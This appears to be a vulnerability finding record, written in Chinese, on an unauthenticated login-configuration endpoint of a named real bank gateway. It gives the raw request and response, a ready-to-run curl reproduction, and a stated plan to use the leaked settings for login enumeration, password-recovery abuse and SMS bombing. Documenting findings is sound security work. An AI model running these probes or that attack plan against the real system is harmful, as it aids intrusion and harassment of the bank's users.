# canaldoconsorciado-gateway 登录配置接口未授权读取

## 结论
`GET /autoatendimento/v1/login/configuracoes?idEmpresa=1` 无需任何认证（无 Cookie / 无 Authorization / 无设备头）即返回 200 与企业级登录认证配置。低危信息泄露。

## 原始请求/响应
```
GET /autoatendimento/v1/login/configuracoes?idEmpresa=1 HTTP/2
Host: canaldoconsorciado-gateway.sicredi.com.br
```
```
HTTP/2 200
{
  "permiteInformarVersaoCota": true,
  "tipoRecuperacaoSenhaHabilitada": "CE",
  "nivelParticularidade": 519,
  "permiteRecuperarSenha": true,
  "tipoLogin": "C",
  "nmChaveSiteRecaptcha": "<REDACTED-RECAPTCHA-SITE-KEY>",
  "snUtilizaRecaptcha": "S",
  "noVersaoRecaptcha": 2,
  "snUtilizaToken": "S",
  "isTokenEmail": true,
  "isTokenSMS": true,
  ...
}
```

## 复现命令
```bash
curl -sS --noproxy '*' -i \
  "https://canaldoconsorciado-gateway.sicredi.com.br/autoatendimento/v1/login/configuracoes?idEmpresa=1"
```

## 判据
- 200 + JSON，含 `tipoLogin` / `tipoRecuperacaoSenhaHabilitada` / `permiteRecuperarSenha` / `nmChaveSiteRecaptcha` / `snUtilizaRecaptcha` / `snUtilizaToken` 中至少数项 → 成立。
- 401/403 或统一鉴权错误体 → 已修复。

## 负控 / 边界（避免过度定级）
- 同网关 `POST /autoatendimento/v1/login/cota` → 400 `"Chave pública não preenchida"`（需要公钥参数，不是未授权）
- 同网关 `GET /cotas` → 500
- 说明网关并非全站裸奔，本端点确为设计上对外（配置下发）但缺鉴权/限流的接口。

## 用途
零成本摸清目标认证机制：登录字段格式、找回密码是否开启及因子、reCAPTCHA 是否生效及版本、OTP 渠道（邮件/短信）→ 为后续登录枚举/找回密码链路/短信轰炸面评估提供依据。

## 溯源
task#34 / finding_id=1176，2026-11-13，本机 curl 直连实测。来源域名与客户信息已按入库规范保留最小必要（目标域名本身作为资产标识）。